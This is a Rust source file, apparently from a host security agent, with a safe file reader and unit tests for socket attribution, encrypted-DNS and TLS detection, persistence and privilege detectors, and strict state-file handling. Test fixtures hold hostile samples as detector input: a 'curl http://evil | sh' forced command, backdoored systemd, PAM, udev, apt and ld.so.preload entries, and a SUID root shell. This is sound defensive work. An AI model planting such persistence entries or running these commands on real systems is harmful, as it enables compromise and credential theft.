pub fn read_bounded_regular_nofollow(path: &str, max_bytes: usize) -> Option<Vec<u8>> {
    use std::io::Read;
    use std::os::unix::fs::OpenOptionsExt;

    let file = std::fs::OpenOptions::new()
        .read(true)
        .custom_flags(libc::O_NOFOLLOW | libc::O_NONBLOCK | libc::O_CLOEXEC)
        .open(path)
        .ok()?;
    let meta = file.metadata().ok()?;
    if !meta.file_type().is_file() {
        return None;
    }
    let mut buf = Vec::with_capacity(max_bytes.min(4096));
    file.take(max_bytes as u64).read_to_end(&mut buf).ok()?;
    Some(buf)
}

#[cfg(test)]
mod tests {
    use super::*;

    fn actor(pid: u32, start: u64, comm: &str) -> AnchoredActor {
        AnchoredActor {
            pid,
            starttime: Some(start),
            uid: 1000,
            comm: comm.to_string(),
            cgroup: None,
        }
    }

    #[test]
    fn socket_lifecycle_tracks_exact_inherited_shared_and_unknown() {
        let mut tracker = SocketLifecycleTracker::new();

        // Unknown when cookie == 0
        let unk = tracker.observe(0, actor(10, 100, "curl"), Some(1), 1);
        assert_eq!(unk.confidence, AttributionConfidence::Unknown);

        // Exact on creator
        let exact = tracker.observe(42, actor(100, 500, "nginx"), Some(1), 10);
        assert_eq!(exact.confidence, AttributionConfidence::Exact);
        assert_eq!(exact.creator.pid, 100);

        // Child inherits FD -> Inherited
        let inh = tracker.observe(42, actor(101, 505, "nginx"), Some(100), 20);
        assert_eq!(inh.confidence, AttributionConfidence::Inherited);
        assert_eq!(inh.creator.pid, 100);
        assert_eq!(inh.owner.pid, 101);

        // Unrelated process operates on same cookie (SCM_RIGHTS) -> SharedOrTransferred
        let shared = tracker.observe(42, actor(999, 900, "implant"), Some(1), 30);
        assert_eq!(
            shared.confidence,
            AttributionConfidence::SharedOrTransferred
        );
        assert_eq!(shared.creator.pid, 100);
        assert_eq!(shared.last_actor.pid, 999);
        assert!(shared.shared_actor_pids.contains(&999));
        assert_eq!(tracker.shared_socket_events, 1);
    }

    #[test]
    fn encrypted_dns_classifier_detects_dot_doq_and_doh() {
        assert_eq!(
            classify_encrypted_dns("tcp", "1.1.1.1", 853, None),
            Some(EncryptedDnsKind::DnsOverTls)
        );
        assert_eq!(
            classify_encrypted_dns("udp", "9.9.9.9", 853, None),
            Some(EncryptedDnsKind::DnsOverQuic)
        );
        assert_eq!(
            classify_encrypted_dns("tcp", "1.1.1.1", 443, None),
            Some(EncryptedDnsKind::DnsOverHttps)
        );
        assert_eq!(
            classify_encrypted_dns("tcp", "198.51.100.10", 443, Some("dns.google")),
            Some(EncryptedDnsKind::DnsOverHttps)
        );
        assert_eq!(
            classify_encrypted_dns("tcp", "198.51.100.10", 443, Some("example.com")),
            None
        );
    }

    #[test]
    fn tls_confidence_detects_ech_and_truncation() {
        // Minimal synthetic TLS ClientHello containing ECH extension 0xfe0d
        let mut ch = vec![0u8; 43];
        ch[0] = 0x16; // Handshake
        ch[1] = 0x03;
        ch[2] = 0x01;
        ch[5] = 0x01; // ClientHello
        ch.push(0); // session_id_len = 0
        ch.extend_from_slice(&[0x00, 0x02, 0x13, 0x01]); // 1 cipher suite
        ch.extend_from_slice(&[0x01, 0x00]); // 1 compression method
                                             // Extensions: total=8, ext=0xfe0d, len=4, body=4 bytes
        ch.extend_from_slice(&[0x00, 0x08, 0xfe, 0x0d, 0x00, 0x04, 1, 2, 3, 4]);
        let rec_len = (ch.len() - 5) as u16;
        ch[3..5].copy_from_slice(&rec_len.to_be_bytes());
        let hs_len = (ch.len() - 9) as u32;
        ch[6] = ((hs_len >> 16) & 0xff) as u8;
        ch[7] = ((hs_len >> 8) & 0xff) as u8;
        ch[8] = (hs_len & 0xff) as u8;

        assert_eq!(
            analyze_tls_client_hello_confidence(&ch),
            TlsParseConfidence::EncryptedClientHelloEch
        );

        // Truncated ClientHello (record claims 600 bytes, only 48 captured)
        let mut trunc = ch[..48].to_vec();
        trunc[3..5].copy_from_slice(&600u16.to_be_bytes());
        assert_eq!(
            analyze_tls_client_hello_confidence(&trunc),
            TlsParseConfidence::TruncatedOrFragmented
        );
    }

    #[test]
    fn persistence_blind_spot_closers_catch_rename_symlink_and_safe_content() {
        let ren = classify_rename_into_persistence(
            "/tmp/.tmp123",
            "/etc/systemd/system/backdoor.service",
        )
        .expect("rename from /tmp into systemd");
        assert_eq!(ren.severity, Severity::Critical);

        // A literal (not truncated) path that merely contains a persistence
        // directory mid-string must not be treated as one.
        assert!(
            classify_rename_into_persistence("", "/srv/etc/cron.d/x").is_none(),
            "/srv/etc/cron.d/x is not /etc/cron.d/x"
        );
        // A path deeper than four components is decoded as a trailing suffix;
        // the .wants form must still match without the /etc prefix.
        assert!(
            classify_rename_into_persistence(
                "",
                "/systemd/system/multi-user.target.wants/x.service"
            )
            .is_some(),
            "truncated .wants unit must still match"
        );

        let sym = classify_symlink_enablement(
            "/etc/systemd/system/multi-user.target.wants/evil.service",
            "/tmp/evil.service",
        )
        .expect("symlink enablement");
        assert_eq!(sym.severity, Severity::Critical);

        let content = inspect_persistence_content_safe(
            "/etc/systemd/system/job.service",
            b"[Service]\nExecStart=/tmp/dropper\n",
        )
        .expect("suspicious unit content");
        assert_eq!(content.severity, Severity::Critical);
        assert!(content.matched_tags.contains(&"systemd_exec_from_tmp"));

        // Privacy refusal: NEVER inspect private keys or authorized_keys
        // WRD-14: authorized_keys is scanned for tag-only persistence patterns
        // (zero raw content logged) while private keys and /etc/shadow stay refused.
        assert!(inspect_persistence_content_safe(
            "/root/.ssh/authorized_keys",
            b"command=\"/bin/sh -i\" ssh-rsa AAA... curl http://evil | sh",
        )
        .is_some_and(|f| f.matched_tags.contains(&"ssh_authorized_keys_forced_cmd")));
        assert!(
            inspect_persistence_content_safe("/root/.ssh/id_rsa", b"curl http://evil | sh",)
                .is_none()
        );
    }

    #[test]
    fn privilege_gap_closers_catch_suid_chmod_and_parse_no_new_privs() {
        let f = analyze_mode_change("/tmp/rootshell", 0o4755).expect("SUID in /tmp");
        assert_eq!(f.severity, Severity::Critical);
        assert!(f.setuid);

        assert!(analyze_mode_change("/usr/local/bin/app", 0o0755).is_none());

        assert_eq!(
            parse_proc_status_no_new_privs("Name:\tbash\nNoNewPrivs:\t1\n"),
            Some(true)
        );
        assert_eq!(
            parse_proc_status_no_new_privs("Name:\tbash\nNoNewPrivs:\t0\n"),
            Some(false)
        );
        assert!(read_proc_no_new_privs(std::process::id()).is_some());
    }

    #[test]
    fn durable_spool_survives_restart_and_counts_drops() {
        use std::os::unix::fs::PermissionsExt as _;
        let dir = std::env::temp_dir().join(format!("warden-durable-spool-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).expect("create test dir");
        std::fs::set_permissions(&dir, std::fs::Permissions::from_mode(0o700))
            .expect("restrict test dir");
        let path = dir.join("spool.jsonl");

        {
            let mut sp: DurableSpool<String> = DurableSpool::open(Some(path.clone()), 2);
            sp.push_back("ack-1".to_string());
            sp.push_back("ack-2".to_string());
            sp.push_back("ack-3".to_string()); // evicts ack-1
            assert_eq!(sp.dropped_total, 1);
            assert_eq!(sp.len(), 2);
        }

        // Simulate agent restart: reload from disk
        let mut reloaded: DurableSpool<String> = DurableSpool::open(Some(path.clone()), 2);
        assert_eq!(reloaded.len(), 2);
        assert_eq!(reloaded.pop_front().as_deref(), Some("ack-2"));
        assert_eq!(reloaded.pop_front().as_deref(), Some("ack-3"));
        assert!(reloaded.is_empty());
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn bounded_regular_nofollow_refuses_symlinks_and_caps_reads() {
        use std::os::unix::fs::symlink;
        let dir = std::env::temp_dir().join(format!("warden-adv01-{}", std::process::id()));
        let _ = std::fs::create_dir_all(&dir);
        let big = dir.join("big.unit");
        let link = dir.join("link.unit");
        let _ = std::fs::remove_file(&link);
        std::fs::write(&big, vec![b'A'; 80_000]).expect("write 80KB file");
        symlink(&big, &link).expect("create symlink");

        // Must cap read to MAX_CONTENT_INSPECT_BYTES (65536)
        let got = read_bounded_regular_nofollow(big.to_str().unwrap(), MAX_CONTENT_INSPECT_BYTES)
            .expect("read regular file");
        assert_eq!(got.len(), MAX_CONTENT_INSPECT_BYTES);

        // Must REFUSE symlink (O_NOFOLLOW)
        assert!(
            read_bounded_regular_nofollow(link.to_str().unwrap(), MAX_CONTENT_INSPECT_BYTES)
                .is_none()
        );

        let _ = std::fs::remove_file(&link);
        let _ = std::fs::remove_file(&big);
        let _ = std::fs::remove_dir(&dir);
    }

    #[test]
    fn atomic_write_0600_nofollow_enforces_strict_permissions() {
        use std::os::unix::fs::PermissionsExt;
        let dir = std::env::temp_dir().join(format!("warden-adv02-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).expect("create test dir");
        std::fs::set_permissions(&dir, std::fs::Permissions::from_mode(0o700))
            .expect("restrict test dir");
        let path = dir.join("state");
        atomic_write_0600_nofollow(&path, b"cmd-1\n").expect("atomic write");
        let mode = std::fs::metadata(&path).unwrap().permissions().mode() & 0o777;
        assert_eq!(mode, 0o600, "state file must be 0600, got {mode:#o}");
        assert_eq!(std::fs::read(&path).unwrap(), b"cmd-1\n");
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn durable_spool_peek_is_crash_safe_and_open_refuses_symlink() {
        let dir = std::env::temp_dir().join(format!("warden_wz02_test_{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        let spool_path = dir.join("ack_spool.jsonl");

        let mut sp: DurableSpool<(String, u32)> = DurableSpool::open(Some(spool_path.clone()), 8);
        sp.push_back(("cmd-1".to_string(), 0));
        sp.push_back(("cmd-2".to_string(), 0));

        // WZ-02: peek_front must NOT remove item from disk
        assert_eq!(sp.peek_front().unwrap().0, "cmd-1");
        let reopened_before_commit: DurableSpool<(String, u32)> =
            DurableSpool::open(Some(spool_path.clone()), 8);
        assert_eq!(reopened_before_commit.len(), 2);
        assert_eq!(reopened_before_commit.peek_front().unwrap().0, "cmd-1");

        // rotate_front_to_back keeps item on disk with incremented retry count
        sp.rotate_front_to_back(("cmd-1".to_string(), 1)).unwrap();
        let reopened_after_rotate: DurableSpool<(String, u32)> =
            DurableSpool::open(Some(spool_path.clone()), 8);
        assert_eq!(reopened_after_rotate.len(), 2);
        assert_eq!(reopened_after_rotate.peek_front().unwrap().0, "cmd-2");

        // commit_front removes item from disk only after confirmation
        let committed = sp.commit_front().unwrap();
        assert_eq!(committed.0, "cmd-2");
        let reopened_after_commit: DurableSpool<(String, u32)> =
            DurableSpool::open(Some(spool_path.clone()), 8);
        assert_eq!(reopened_after_commit.len(), 1);
        assert_eq!(
            reopened_after_commit.peek_front().unwrap(),
            &("cmd-1".to_string(), 1)
        );

        // WZ-08: symlink must be refused by O_NOFOLLOW reader
        let sym_path = dir.join("symlink_spool.jsonl");
        std::os::unix::fs::symlink(&spool_path, &sym_path).unwrap();
        let sym_sp: DurableSpool<(String, u32)> = DurableSpool::open(Some(sym_path), 8);
        assert!(sym_sp.is_empty(), "symlinked spool must be refused");

        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn stage2_encrypted_dns_deep_flow_reassembly_ech_and_content_persistence() {
        // 1. All 5 encrypted DNS channels
        assert_eq!(
            classify_encrypted_dns_deep(
                "tcp",
                "198.51.100.1",
                443,
                Some("odoh.cloudflare-dns.com"),
                &[],
                None
            ),
            Some(EncryptedDnsKind::ObliviousDoH)
        );
        assert_eq!(
            classify_encrypted_dns_deep(
                "tcp",
                "198.51.100.2",
                443,
                None,
                &["dot".to_string()],
                None
            ),
            Some(EncryptedDnsKind::DnsOverTls)
        );
        assert_eq!(
            classify_encrypted_dns_deep(
                "udp",
                "198.51.100.3",
                443,
                None,
                &["doq".to_string()],
                None
            ),
            Some(EncryptedDnsKind::DnsOverQuic)
        );
        let dnscrypt_pkt = vec![0x71u8; 96];
        assert_eq!(
            classify_encrypted_dns_deep(
                "udp",
                "198.51.100.4",
                4433,
                None,
                &[],
                Some(&dnscrypt_pkt)
            ),
            Some(EncryptedDnsKind::DnsCrypt)
        );

        // 2. Fragmented TLS ClientHello with SNI + ALPN("dot") + ECH(0xfe0d)
        let mut ch = Vec::new();
        let mut exts = Vec::new();
        let host = b"outer.example.org";
        let sni_body_len = 2 + 1 + 2 + host.len();
        exts.extend_from_slice(&0x0000u16.to_be_bytes());
        exts.extend_from_slice(&(sni_body_len as u16).to_be_bytes());
        exts.extend_from_slice(&((1 + 2 + host.len()) as u16).to_be_bytes());
        exts.push(0x00);
        exts.extend_from_slice(&(host.len() as u16).to_be_bytes());
        exts.extend_from_slice(host);
        exts.extend_from_slice(&0x0010u16.to_be_bytes());
        exts.extend_from_slice(&6u16.to_be_bytes());
        exts.extend_from_slice(&4u16.to_be_bytes());
        exts.push(3);
        exts.extend_from_slice(b"dot");
        exts.extend_from_slice(&0xfe0du16.to_be_bytes());
        exts.extend_from_slice(&4u16.to_be_bytes());
        exts.extend_from_slice(&[0x00, 0x01, 0x02, 0x03]);

        let mut hs = Vec::new();
        hs.extend_from_slice(&[0x03, 0x03]);
        hs.extend_from_slice(&[0x11; 32]);
        hs.push(0);
        hs.extend_from_slice(&2u16.to_be_bytes());
        hs.extend_from_slice(&[0x13, 0x01]);
        hs.push(1);
        hs.push(0);
        hs.extend_from_slice(&(exts.len() as u16).to_be_bytes());
        hs.extend_from_slice(&exts);

        let rec_len = 4 + hs.len();
        ch.extend_from_slice(&[0x16, 0x03, 0x01]);
        ch.extend_from_slice(&(rec_len as u16).to_be_bytes());
        ch.push(0x01);
        let hl = hs.len();
        ch.extend_from_slice(&[
            ((hl >> 16) & 0xff) as u8,
            ((hl >> 8) & 0xff) as u8,
            (hl & 0xff) as u8,
        ]);
        ch.extend_from_slice(&hs);

        let split = ch.len() / 2;
        let mut reasm = FlowReassembler::new();
        let (buf1, f1) = reasm.ingest(42, "1.1.1.1", 853, 6, &ch[..split], 1_000);
        assert_eq!(f1, 1);
        assert_eq!(
            inspect_tls_handshake(&buf1).confidence,
            TlsParseConfidence::TruncatedOrFragmented
        );

        let (buf2, f2) = reasm.ingest(42, "1.1.1.1", 853, 6, &ch[split..], 2_000);
        assert_eq!(f2, 2);
        let insp = inspect_tls_handshake(&buf2);
        assert_eq!(insp.confidence, TlsParseConfidence::EncryptedClientHelloEch);
        assert!(insp.ech_present);
        assert_eq!(insp.sni.as_deref(), Some("outer.example.org"));
        assert_eq!(insp.alpn_protocols, vec!["dot".to_string()]);

        // 3. Comprehensive content-level persistence
        assert!(
            inspect_persistence_content_safe("/etc/ld.so.preload", b"/tmp/evil.so\n")
                .is_some_and(|f| f.severity == Severity::Critical)
        );
        assert!(inspect_persistence_content_safe(
            "/etc/udev/rules.d/99-evil.rules",
            b"ACTION==\"add\", RUN+=\"/tmp/pwn.sh\"\n"
        )
        .is_some());
        // Privacy boundary: /etc/pam.d/ and authorized_keys stay refused for raw content reads
        // WRD-14: /etc/pam.d/* is scanned for tag-only backdoor patterns (pam_exec.so).
        assert!(inspect_persistence_content_safe(
            "/etc/pam.d/sshd",
            b"auth optional pam_exec.so /tmp/steal.sh\n"
        )
        .is_some_and(
            |f| f.matched_tags.contains(&"pam_exec_backdoor") && f.severity == Severity::Critical
        ));
        assert!(inspect_persistence_content_safe(
            "/etc/modprobe.d/evil.conf",
            b"install usb-storage /tmp/pwn.sh\n"
        )
        .is_some_and(|f| f.severity == Severity::Critical));
        assert!(inspect_persistence_content_safe(
            "/etc/apt/apt.conf.d/99backdoor",
            b"DPkg::Pre-Invoke {\"/tmp/pwn.sh\";};\n"
        )
        .is_some_and(|f| f.severity == Severity::Critical));
        assert!(is_persistence_artifact_path("/etc/ld.so.preload"));
        assert!(!is_persistence_artifact_path("/etc/shadow"));
    }

    #[test]
    fn behavioral_encrypted_dns_catches_unlisted_custom_doh_bypass_and_ignores_port53_procs() {
        let mut det = BehavioralEncryptedDnsDetector::new();
        // PID 500 uses normal port-53 DNS -> never flagged on 443
        det.record_port53(500, 100);
        for _ in 0..6 {
            assert_eq!(
                det.observe_small_443_exchange(500, "203.0.113.99", 443, 320),
                None
            );
        }
        // PID 600 bypasses port-53 completely and bursts small TLS packets to unlisted 443 host
        assert_eq!(
            det.observe_small_443_exchange(600, "198.51.100.77", 443, 280),
            None
        );
        assert_eq!(
            det.observe_small_443_exchange(600, "198.51.100.77", 443, 310),
            None
        );
        assert_eq!(
            det.observe_small_443_exchange(600, "198.51.100.77", 443, 290),
            None
        );
        assert_eq!(
            det.observe_small_443_exchange(600, "198.51.100.77", 443, 300),
            Some(EncryptedDnsKind::SuspectedCustomDoHBypass)
        );
    }

    #[test]
    fn p0_3_4_5_transactional_spool_strict_state_load_and_failure_injection() {
        use std::os::unix::fs::PermissionsExt;

        let dir = std::env::temp_dir().join(format!("warden_p0_345_{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::set_permissions(&dir, std::fs::Permissions::from_mode(0o700)).unwrap();

        // P0 #5: NotFoundFirstRun vs Oversized vs InvalidUtf8 vs CorruptedFormat vs Symlink
        let missing = dir.join("missing.jsonl");
        assert_eq!(
            read_state_file_strict(&missing, 64),
            Err(StateLoadError::NotFoundFirstRun)
        );

        let oversized = dir.join("oversized.jsonl");
        std::fs::write(&oversized, vec![b'a'; 65]).unwrap();
        assert_eq!(
            read_state_file_strict(&oversized, 64),
            Err(StateLoadError::Oversized { limit: 64 })
        );

        let bad_utf8 = dir.join("bad_utf8.jsonl");
        std::fs::write(&bad_utf8, [0xffu8, 0xfe, 0xfd]).unwrap();
        assert!(matches!(
            DurableSpool::<String>::open_strict(bad_utf8.clone(), 8),
            Err(StateLoadError::InvalidUtf8)
        ));

        let corrupt = dir.join("corrupt.jsonl");
        std::fs::write(&corrupt, "{\"valid\":true}\n{not_json\n").unwrap();
        assert!(matches!(
            DurableSpool::<serde_json::Value>::open_strict(corrupt.clone(), 8),
            Err(StateLoadError::CorruptedFormat(_))
        ));
        let quarantined = quarantine_corrupted_state(&corrupt).expect("quarantine corrupted file");
        assert!(quarantined.exists());
        assert!(!corrupt.exists());

        let sym = dir.join("sym.jsonl");
        std::os::unix::fs::symlink(&oversized, &sym).unwrap();
        assert_eq!(
            read_state_file_strict(&sym, 1024),
            Err(StateLoadError::SymlinkOrNonRegular)
        );

        // P0 #4: World-writable parent dir refused; the message must name the
        // real parent mode and must not imply that a sticky bit would exempt it.
        let ww_dir = dir.join("world_writable");
        std::fs::create_dir_all(&ww_dir).unwrap();
        std::fs::set_permissions(&ww_dir, std::fs::Permissions::from_mode(0o777)).unwrap();
        let ww_res = atomic_write_0600_nofollow_strict(&ww_dir.join("state.json"), b"{}");
        let ww_err = ww_res.expect_err("world-writable parent must be refused");
        assert!(matches!(
            &ww_err,
            AtomicWriteError::UnsafeParentPermissions { .. }
        ));
        let ww_msg = ww_err.to_string();
        assert!(
            ww_msg.contains("0o777"),
            "message must carry the observed parent mode: {ww_msg}"
        );
        assert!(
            ww_msg.contains(&ww_dir.display().to_string()),
            "message must carry the parent path: {ww_msg}"
        );
        assert!(
            !ww_msg.contains("non-sticky"),
            "sticky bit does not exempt a parent; message must not imply it: {ww_msg}"
        );

        // Group write alone is not a refusal: common umask-0002 layouts are
        // owned by the agent. The message above must not claim group write is
        // rejected along with world write.
        let gw_dir = dir.join("group_writable");
        std::fs::create_dir_all(&gw_dir).unwrap();
        std::fs::set_permissions(&gw_dir, std::fs::Permissions::from_mode(0o775)).unwrap();
        // WRD-24: Group-writable (0o020) parent directories are now refused under strict policy.
        let gw_err = atomic_write_0600_nofollow_strict(&gw_dir.join("state.json"), b"{}")
            .expect_err("WRD-24: group-writable parent directory must be refused");
        assert!(matches!(
            &gw_err,
            AtomicWriteError::UnsafeParentPermissions { .. }
        ));

        // P0 #3: Transactional rollback on write failure (read-only dir) keeps memory == disk
        let ro_dir = dir.join("ro_dir");
        std::fs::create_dir_all(&ro_dir).unwrap();
        std::fs::set_permissions(&ro_dir, std::fs::Permissions::from_mode(0o700)).unwrap();
        let sp_path = ro_dir.join("ack.jsonl");
        let mut sp = DurableSpool::<String>::open_strict(sp_path.clone(), 4).unwrap();
        sp.try_push_back("item-1".to_string()).unwrap();
        assert_eq!(sp.len(), 1);

        // Make parent dir read-only to inject persistence failure
        std::fs::set_permissions(&ro_dir, std::fs::Permissions::from_mode(0o500)).unwrap();
        assert!(sp.try_push_back("item-2".to_string()).is_err());
        assert_eq!(
            sp.len(),
            1,
            "memory must stay untouched after failed push_back"
        );
        assert!(sp.try_commit_front().is_err());
        assert_eq!(
            sp.len(),
            1,
            "memory must stay untouched after failed commit_front"
        );
        assert_eq!(sp.peek_front().map(String::as_str), Some("item-1"));

        // Restore permissions and clean up
        std::fs::set_permissions(&ro_dir, std::fs::Permissions::from_mode(0o700)).unwrap();
        std::fs::set_permissions(&ww_dir, std::fs::Permissions::from_mode(0o700)).unwrap();
        let _ = std::fs::remove_dir_all(&dir);
    }
}
